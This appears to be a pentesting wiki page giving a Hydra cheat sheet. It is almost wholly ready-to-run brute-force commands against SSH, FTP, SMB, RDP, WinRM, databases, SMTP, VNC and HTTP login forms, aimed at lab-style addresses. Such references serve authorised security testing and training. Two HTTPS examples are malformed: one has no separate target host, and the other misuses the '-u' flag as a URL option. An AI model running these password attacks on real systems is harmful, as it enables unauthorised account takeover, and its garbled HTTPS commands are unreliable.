---
title: "Hydra Cheat Sheet: Network Logins and Web Form Password Testing"
description: >-
  Hydra commands for network service and web form authentication tests, including credential lists, response markers, HTTPS and connection limits.
icon: rocket
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Hydra

## Hydra — Cheat Sheet

{% hint style="info" %}
**What is Hydra?**

Hydra submits username and password candidates to network authentication services. Unlike offline hash recovery, each attempt reaches the service; module selection and reliable success criteria determine whether reported matches are meaningful.
{% endhint %}

<details open>

<summary>Core Flags</summary>

{% code title="Single username" overflow="wrap" %}
```text
-l admin
```
{% endcode %}

{% code title="Username wordlist" overflow="wrap" %}
```text
-L usernames.txt
```
{% endcode %}

{% code title="Single password" overflow="wrap" %}
```text
-p password123
```
{% endcode %}

{% code title="Password wordlist" overflow="wrap" %}
```text
-P /usr/share/wordlists/rockyou.txt
```
{% endcode %}

{% code title="Colon-separated credentials file (user:pass format)" overflow="wrap" %}
```text
-C creds.txt
```
{% endcode %}

{% code title="Number of parallel connections (default: 16)" overflow="wrap" %}
```text
-t 16
```
{% endcode %}

{% code title="Stop after first valid login found" overflow="wrap" %}
```text
-f
```
{% endcode %}

{% code title="Verbose output" overflow="wrap" %}
```text
-v
```
{% endcode %}

{% code title="Show each attempt (very verbose)" overflow="wrap" %}
```text
-V
```
{% endcode %}

{% code title="Custom port" overflow="wrap" %}
```text
-s 2222
```
{% endcode %}

</details>

<details open>

<summary>Network Protocols</summary>

{% code title="SSH brute force" overflow="wrap" %}
```bash
hydra -l root -P wordlist.txt ssh://10.10.10.10
```
{% endcode %}

{% code title="FTP brute force" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt ftp://10.10.10.10
```
{% endcode %}

{% code title="SMB brute force (Windows shares)" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt smb://10.10.10.10
```
{% endcode %}

{% code title="RDP brute force" overflow="wrap" %}
```bash
hydra -l administrator -P wordlist.txt rdp://10.10.10.10
```
{% endcode %}

{% code title="WinRM brute force" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt 10.10.10.10 winrm
```
{% endcode %}

{% code title="MySQL brute force" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt 10.10.10.10 mysql
```
{% endcode %}

{% code title="MSSQL brute force" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt 10.10.10.10 mssql
```
{% endcode %}

{% code title="SMTP email authentication brute force" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt smtp://10.10.10.10
```
{% endcode %}

{% code title="VNC brute force" overflow="wrap" %}
```bash
hydra -l root -P wordlist.txt 10.10.10.10 vnc
```
{% endcode %}

</details>

<details open>

<summary>HTTP Form Attacks</summary>

{% code title="HTTP POST form — failure string detection" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt 10.10.10.10 http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials"
```
{% endcode %}

{% code title="HTTP POST form — success string detection" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt 10.10.10.10 http-post-form "/login:username=^USER^&password=^PASS^:S=Welcome"
```
{% endcode %}

{% code title="HTTP GET form brute force" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt 10.10.10.10 http-get-form "/login:user=^USER^&pass=^PASS^:F=error"
```
{% endcode %}

{% code title="HTTP POST form with session cookie" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt 10.10.10.10 http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid:H=Cookie\: PHPSESSID=abc123"
```
{% endcode %}

{% code title="HTTP form on non-standard port" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt -s 8080 10.10.10.10 http-post-form "/login:user=^USER^&pass=^PASS^:F=error"
```
{% endcode %}

</details>

<details open>

<summary>HTTPS &amp; Proxy</summary>

{% code title="HTTPS POST form" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt https-post-form "target.com/login:user=^USER^&pass=^PASS^:F=error"
```
{% endcode %}

{% code title="HTTPS with full URL" overflow="wrap" %}
```bash
hydra -l admin -P wordlist.txt -u https://target.com http-post-form "/login:user=^USER^&pass=^PASS^:F=error"
```
{% endcode %}

</details>
